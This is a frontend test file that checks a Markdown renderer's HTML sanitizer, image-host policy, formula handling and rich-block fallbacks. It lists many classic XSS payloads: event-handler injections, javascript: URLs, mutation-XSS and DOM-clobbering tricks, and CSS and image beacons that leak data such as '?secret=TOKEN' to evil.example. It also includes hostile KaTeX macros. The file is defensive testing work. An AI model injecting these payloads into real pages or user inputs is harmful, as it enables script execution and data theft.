// @vitest-environment jsdom
import { isProviderImageUrl } from '@app/protocol';
import { lazy, type ComponentType } from 'react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { waitFor } from '../../../../test/app';
import { cleanup, click, render } from '../../../../test/dom';
import { Markdown } from './Markdown';
import type { MarkdownProfile } from './policy';
import { RichBlock, type RichViewProps } from './RichBlock';
import { sanitizeMarkdownHtml } from './sanitize';

afterEach(cleanup);

const PROFILES: readonly MarkdownProfile[] = ['chat', 'document'];

/** Classic payloads: each one tries to run script, load something or leave its place. */
const PAYLOADS: readonly string[] = [
  '<img src=x onerror=alert(1)>',
  '<img src="https://evil.example/p.png" onerror="alert(1)" onload="alert(1)">',
  '<svg onload=alert(1)>',
  '<svg><script>alert(1)</script></svg>',
  '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
  '<a href="javascript:alert(1)">x</a>',
  '<a href="JaVaScRiPt:alert(1)">x</a>',
  '<a href=" javascript:alert(1)">x</a>',
  '<a href="java\tscript:alert(1)">x</a>',
  '<a href="&#106;avascript:alert(1)">x</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<a href="vbscript:msgbox(1)">x</a>',
  '<a href="https://example.com" onclick="alert(1)" onmouseover="alert(1)">x</a>',
  '[x](javascript:alert(1)) [y](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
  '<details open ontoggle=alert(1)><summary onclick=alert(1)>x</summary>y</details>',
  '<details><summary>a</summary>\n\n</details></details></div></section></article><script>alert(1)</script><div onclick=alert(1)>out',
  '<iframe src="https://evil.example"></iframe>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
  '<form action="https://evil.example"><input name="password"><button>Go</button></form>',
  '<input type="text" value="x" onfocus=alert(1) autofocus>',
  '<textarea onfocus=alert(1) autofocus></textarea><select onchange=alert(1)><option>x</select>',
  '<style>* { background: url(https://evil.example/leak) }</style>',
  '<p style="background: url(https://evil.example/leak)">styled</p>',
  '<div style="position:fixed;inset:0;background:red">overlay</div>',
  '<link rel="stylesheet" href="https://evil.example/x.css"><base href="https://evil.example/">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<video src="https://evil.example/v.mp4" autoplay onerror=alert(1)></video>',
  '<audio src="https://evil.example/a.mp3" autoplay></audio>',
  '<video><source src="https://evil.example/v.mp4" onerror=alert(1)></video>',
  '<picture><source srcset="data:image/svg+xml,<svg onload=alert(1)>"><img src="https://evil.example/x.png"></picture>',
  '<picture><source srcset="https://evil.example/a.png 1x, https://evil.example/b.png 2x"><img src="data:image/gif;base64,R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs="></picture>',
  '<img src="data:image/svg+xml,%3Csvg onload=alert(1)%3E">',
  '<img src="javascript:alert(1)">',
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  '<p title="</p><script>alert(1)</script>">t</p>',
  '<table><tr><td background="https://evil.example/leak">x</td></tr></table>',
  '<body onload=alert(1)><marquee onstart=alert(1)>x</marquee>',
  '<a id="location" name="cookie">clobber</a><p id="getElementById">x</p><div id="main" name="body">y</div>',
  '<span class="md-task md-task-checked"></span><blockquote class="md-alert md-alert-note">forged</blockquote><span class="md-math">\\href{javascript:alert(1)}{x}</span>',
  '```html\n<script>alert(1)</script>\n```',
  '<!--><script>alert(1)</script>-->',
  '<![CDATA[<script>alert(1)</script>]]>',
  '<?php echo 1; ?><!DOCTYPE html><html><head><script>alert(1)</script></head></html>',
];

const FORBIDDEN =
  // An `svg` of the application's own icons (alerts, copy) is the only one there may be.
  'script, style, iframe, object, embed, form, textarea, select, button[formaction], link, meta, base, svg:not([data-icon]), math, video, audio, source, picture, marquee, body, html, head, noscript';

function inspect(page: HTMLElement, profile: MarkdownProfile, payload: string): void {
  const label = `${profile}: ${payload.slice(0, 60)}`;
  // What the text drew; the page around it is checked by the caller.
  const container = page.querySelector<HTMLElement>('[data-markdown]');
  if (container === null) throw new Error(`${label}: nothing was drawn`);
  expect(page.querySelector(FORBIDDEN), label).toBeNull();
  expect(container.querySelector(FORBIDDEN), label).toBeNull();
  for (const element of container.querySelectorAll('*')) {
    for (const attribute of element.attributes) {
      expect(attribute.name.startsWith('on'), `${label}: ${attribute.name}`).toBe(false);
      expect(attribute.value, `${label}: ${attribute.name}`).not.toMatch(
        /^\s*(?:javascript|vbscript|data):/i,
      );
    }
    expect((element as HTMLElement).style.cssText, label).not.toMatch(/url\(|position|inset/);
  }
  // The only input is the task box the renderer draws itself.
  for (const input of container.querySelectorAll('input')) {
    expect([input.type, input.disabled], label).toEqual(['checkbox', true]);
  }
  for (const link of container.querySelectorAll('a')) {
    const href = link.getAttribute('href') ?? '';
    expect(href, label).toMatch(/^(?:https?:|mailto:|#)/);
    if (!href.startsWith('#'))
      expect([link.target, link.rel]).toEqual(['_blank', 'noopener noreferrer']);
  }
  for (const image of container.querySelectorAll('img')) {
    // Never in chat; in a document, from the provider's image hosts only.
    expect(profile, label).toBe('document');
    expect(isProviderImageUrl(image.src), `${label}: ${image.src}`).toBe(true);
    expect(image.getAttribute('referrerpolicy')).toBe('no-referrer');
  }
  for (const element of container.querySelectorAll('[id], [name]')) {
    expect(element.id, label).toMatch(/user-content-/);
    expect(element.hasAttribute('name'), label).toBe(false);
  }
}

describe('Markdown security: classic payloads', () => {
  it.each(PROFILES)('nothing of %s content runs, loads or leaves its place', (profile) => {
    const alert = vi.spyOn(window, 'alert').mockImplementation(() => undefined);
    for (const payload of PAYLOADS) {
      const { container } = render(
        <main id="main">
          <p id="outside">Outside</p>
          <Markdown text={payload} profile={profile} />
        </main>,
      );
      inspect(container, profile, payload);
      // The application's own ids are still its own.
      expect(document.getElementById('main')).toBe(container.firstElementChild);
      expect(document.getElementById('outside')?.textContent).toBe('Outside');
      // Whatever closing tags the text wrote, it is still inside its root.
      const root = container.querySelector('[data-markdown]');
      for (const element of container.querySelectorAll('main > *')) {
        expect(element === root || element.id === 'outside', payload).toBe(true);
      }
      cleanup();
    }
    expect(alert).not.toHaveBeenCalled();
    alert.mockRestore();
  });

  it('shows a refused tag as the text it was written as', () => {
    const { container } = render(
      <Markdown text={'A `Map<string, number>` is an Array<string>, <script>alert(1)</script>.'} />,
    );
    expect(container.textContent).toBe(
      'A Map<string, number> is an Array<string>, <script>alert(1)</script>.',
    );
  });

  it('keeps a nested <details> that closes too much inside its own block', () => {
    const { container } = render(
      <Markdown
        text={[
          '<details><summary>outer</summary>',
          '',
          '<details><summary>inner</summary>',
          '',
          'deep',
          '',
          '</details></details></details></details>',
          '',
          'after',
        ].join('\n')}
      />,
    );
    const outer = container.querySelector('details');
    expect(outer?.querySelector('details')?.textContent).toContain('deep');
    const after = Array.from(container.querySelectorAll('p')).find(
      (paragraph) => paragraph.textContent === 'after',
    );
    expect(after?.closest('details')).toBeNull();
    expect(after?.closest('[data-markdown]')).not.toBeNull();
  });

  it('prefixes ids so they shadow nothing, and never writes a name', () => {
    render(
      <Markdown
        text={'<a id="location" name="cookie">x</a> <p id="body">y</p>\n\n# getElementById'}
        profile="document"
      />,
    );
    for (const name of ['location', 'cookie', 'body', 'getelementbyid']) {
      expect(document.getElementById(name), name).toBeNull();
      expect((window as unknown as Record<string, unknown>)[name]).not.toBeInstanceOf(Element);
    }
    expect(document.querySelector('[name]')).toBeNull();
    expect(typeof document.getElementById).toBe('function');
    expect(document.querySelector('[id$="user-content-location"]')?.textContent).toBe('x');
  });

  it('gives the sanitised tree and nothing else when asked for HTML it does not know', () => {
    const fragment = sanitizeMarkdownHtml(
      '<p onclick="alert(1)" style="color:red" data-x="1" aria-label="y" class="k">t</p><!-- c --><custom-element>z</custom-element>',
      'document',
    );
    const [paragraph] = fragment.children;
    expect(Array.from(paragraph?.attributes ?? [], (attribute) => attribute.name)).toEqual([
      'class',
    ]);
    expect(fragment.querySelector('custom-element')).toBeNull();
    expect(fragment.textContent).toBe('tz');
    expect(Array.from(fragment.childNodes).some((node) => node.nodeType === 8)).toBe(false);
    // Inert: the nodes are not the page's.
    expect(paragraph?.ownerDocument).not.toBe(document);
  });
});

describe('Markdown security: what may load', () => {
  const REMOTE = [
    '![Pixel](https://evil.example/pixel.png?secret=TOKEN)',
    '<img src="https://evil.example/pixel.png?secret=TOKEN" alt="Pixel">',
    '<picture><source srcset="https://evil.example/a.png"><img src="https://evil.example/b.png" alt="Pixel"></picture>',
    '[![Pixel](https://evil.example/pixel.png)](https://example.com)',
    '<video src="https://evil.example/v.mp4"></video><audio src="https://evil.example/a.mp3"></audio>',
    '<img src="https://camo.githubusercontent.com/sig/68747470" alt="Pixel">',
    '![Pixel](https://raw.githubusercontent.com/attacker/repo/main/p.png?secret=TOKEN)',
  ].join('\n\n');

  it('in chat, no element that fetches is ever drawn: an image is a link', () => {
    const { container } = render(<Markdown text={REMOTE} />);
    expect(container.querySelector('img, picture, source, video, audio, iframe, link')).toBeNull();
    for (const element of container.querySelectorAll('*')) {
      expect(element.hasAttribute('src'), element.outerHTML).toBe(false);
      expect(element.hasAttribute('srcset'), element.outerHTML).toBe(false);
      expect((element as HTMLElement).style.cssText).toBe('');
    }
    const [first] = container.querySelectorAll('a');
    expect(first?.textContent).toBe('Pixel');
    expect(first?.getAttribute('href')).toBe('https://evil.example/pixel.png?secret=TOKEN');
  });

  it('in chat, a map and a 3D model stay code: no tile request, no WebGL context', () => {
    const { container } = render(
      <Markdown
        text={[
          '```geojson',
          '{"type":"Point","coordinates":[2.35,48.85]}',
          '```',
          '',
          '```stl',
          'solid x',
          'endsolid x',
          '```',
        ].join('\n')}
      />,
    );
    expect(container.querySelectorAll('pre')).toHaveLength(2);
    expect(container.querySelector('[data-rich]')).toBeNull();
  });

  it("in a document, an image loads from the provider's image hosts only; any other stays a link", () => {
    const proxied =
      'https://camo.githubusercontent.com/sig/68747470733a2f2f6578616d706c652e636f6d2f6f6b2e706e67';
    const { container } = render(
      <Markdown
        profile="document"
        text={[
          '![Proxied](https://example.com/ok.png)',
          '![Unknown](https://example.com/unknown.png)',
          '![Lying](https://example.com/lying.png)',
          '![Insecure](http://camo.githubusercontent.com/sig/00)',
          '![Lookalike](https://camo.githubusercontent.com.evil.example/sig/00)',
          '![Credentials](https://user:pass@camo.githubusercontent.com/sig/00)',
          '![Inline](data:image/png;base64,iVBORw0KGgo=)',
          '![Upload](https://github.com/user-attachments/assets/0f8c2f1e-0d6c-4f0c-9d5a-1b2c3d4e5f60)',
          '![Profile](https://github.com/octocat.png)',
        ].join('\n\n')}
        rendered={{
          images: [
            { source: 'https://example.com/ok.png', url: proxied },
            // A server that would lie about the host is not believed.
            { source: 'https://example.com/lying.png', url: 'https://evil.example/pixel.png' },
          ],
          links: [],
        }}
      />,
    );
    expect(
      Array.from(container.querySelectorAll('img'), (image) => [image.alt, image.src]),
    ).toEqual([
      ['Proxied', proxied],
      ['Upload', 'https://github.com/user-attachments/assets/0f8c2f1e-0d6c-4f0c-9d5a-1b2c3d4e5f60'],
    ]);
    expect(Array.from(container.querySelectorAll('a'), (link) => link.textContent)).toEqual([
      'Unknown',
      'Lying',
      'Insecure',
      'Lookalike',
      'Profile',
    ]);
    // No destination at all for credentials in an address or an inline image.
    expect(container.textContent).toContain('Credentials');
    expect(container.textContent).toContain('Inline');
  });

  it('asks to read the document again when a signed image no longer loads, once per reading', () => {
    const onImageError = vi.fn();
    const signed =
      'https://private-user-images.githubusercontent.com/1/2-0f8c2f1e-0d6c-4f0c-9d5a-1b2c3d4e5f60.png?jwt=a.b.c';
    const { container } = render(
      <Markdown
        profile="document"
        text="![Shot](https://github.com/user-attachments/assets/0f8c2f1e-0d6c-4f0c-9d5a-1b2c3d4e5f60)"
        rendered={{
          images: [
            {
              source:
                'https://github.com/user-attachments/assets/0f8c2f1e-0d6c-4f0c-9d5a-1b2c3d4e5f60',
              url: signed,
            },
          ],
          links: [],
        }}
        onImageError={onImageError}
      />,
    );
    const image = container.querySelector('img');
    expect(image?.src).toBe(signed);
    image?.dispatchEvent(new Event('error'));
    expect(onImageError).toHaveBeenCalledWith(signed);
  });
});

describe('Markdown security: formulas', () => {
  it('draws nothing a formula asks to link, load or style, and keeps a runaway one as source', async () => {
    const hostile = [
      '\\href{javascript:alert(1)}{click}',
      '\\url{javascript:alert(1)}',
      '\\includegraphics[width=10em]{https://evil.example/leak.png}',
      '\\htmlStyle{background:url(https://evil.example/leak)}{x}',
      '\\htmlData{onclick=alert(1)}{x}',
      '\\htmlId{main}{x}',
      '\\def\\a{\\a\\a}\\a',
      '\\rule{99999em}{99999em}',
    ];
    const { container } = render(
      <Markdown
        text={[
          'First $x^2$ is fine.',
          ...hostile.map((tex) => `Formula $${tex}$ here.`),
          `Long $${'x'.repeat(4001)}$ one.`,
        ].join('\n\n')}
      />,
    );
    await waitFor(() => container.querySelector('.katex'));
    expect(container.querySelector('a, img, [onclick], #main')).toBeNull();
    for (const element of container.querySelectorAll<HTMLElement>('[style]')) {
      expect(element.style.cssText).not.toMatch(/url\(/);
      // A rule cannot be larger than the bound on a formula's sizes.
      for (const [, size] of element.style.cssText.matchAll(/(-?[\d.]+)em/g)) {
        expect(Math.abs(Number(size))).toBeLessThanOrEqual(40);
      }
    }
    // A macro that expands forever is stopped by the expansion bound: its source stays.
    expect(container.textContent).toContain('$\\def\\a{\\a\\a}\\a$');
    // Over the length limit: never given to the library.
    expect(container.textContent).toContain(`$${'x'.repeat(4001)}$`);
  });
});

describe('RichBlock: the source stays readable', () => {
  const view = (body: (props: RichViewProps) => null | never) =>
    lazy(() =>
      Promise.resolve({
        default: ((props: RichViewProps) => body(props)) as ComponentType<RichViewProps>,
      }),
    );

  it('shows the source while the view loads, and for good when it fails or throws', async () => {
    const Never = lazy(
      () => new Promise<{ default: ComponentType<RichViewProps> }>(() => undefined),
    );
    const loading = render(
      <RichBlock what="diagram" source="graph TD" info="mermaid" maxLength={100} View={Never} />,
    );
    expect(loading.container.querySelector('pre')?.textContent).toBe('graph TD');
    expect(loading.container.querySelector('[data-rich]')?.getAttribute('data-rich')).toBe(
      'loading',
    );
    expect(loading.container.querySelector('button[aria-pressed]')).toBeNull();
    cleanup();

    const Failing = view(({ onState }) => {
      queueMicrotask(() => {
        onState('failed');
      });
      return null;
    });
    const failed = render(
      <RichBlock what="diagram" source="graph TD" info="mermaid" maxLength={100} View={Failing} />,
    );
    await waitFor(() => failed.container.querySelector('[data-rich="failed"]'));
    expect(failed.container.querySelector('pre')?.textContent).toBe('graph TD');
    expect(failed.container.textContent).toContain('The diagram could not be drawn');
    cleanup();

    const errors = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    const Throwing = view(() => {
      throw new Error('hostile input');
    });
    const thrown = render(
      <RichBlock what="map" source="{}" info="json" maxLength={100} View={Throwing} />,
    );
    await waitFor(() => thrown.container.querySelector('[data-rich="failed"]'));
    expect(thrown.container.querySelector('pre')?.textContent).toBe('{}');
    errors.mockRestore();
  });

  it('never hands a source over the limit to the view', async () => {
    const mounted = vi.fn();
    const Counting = view(() => {
      mounted();
      return null;
    });
    const { container } = render(
      <RichBlock what="map" source={'x'.repeat(101)} info="json" maxLength={100} View={Counting} />,
    );
    await Promise.resolve();
    expect(container.querySelector('[data-rich]')?.getAttribute('data-rich')).toBe('failed');
    expect(container.textContent).toContain('Too large to draw as a map');
    expect(mounted).not.toHaveBeenCalled();
  });

  it('switches between the drawing and its source once drawn', async () => {
    const Ready = view(({ onState }) => {
      queueMicrotask(() => {
        onState('ready');
      });
      return null;
    });
    const { container } = render(
      <RichBlock what="diagram" source="graph TD" info="mermaid" maxLength={100} View={Ready} />,
    );
    const toggle = await waitFor(() =>
      container.querySelector<HTMLButtonElement>('button[aria-pressed]'),
    );
    expect(container.querySelector('pre')).toBeNull();
    expect(toggle.textContent).toBe('Show source');
    click(toggle);
    expect(container.querySelector('pre')?.textContent).toBe('graph TD');
    expect(toggle.textContent).toBe('Show diagram');
    click(toggle);
    expect(container.querySelector('pre')).toBeNull();
  });
});
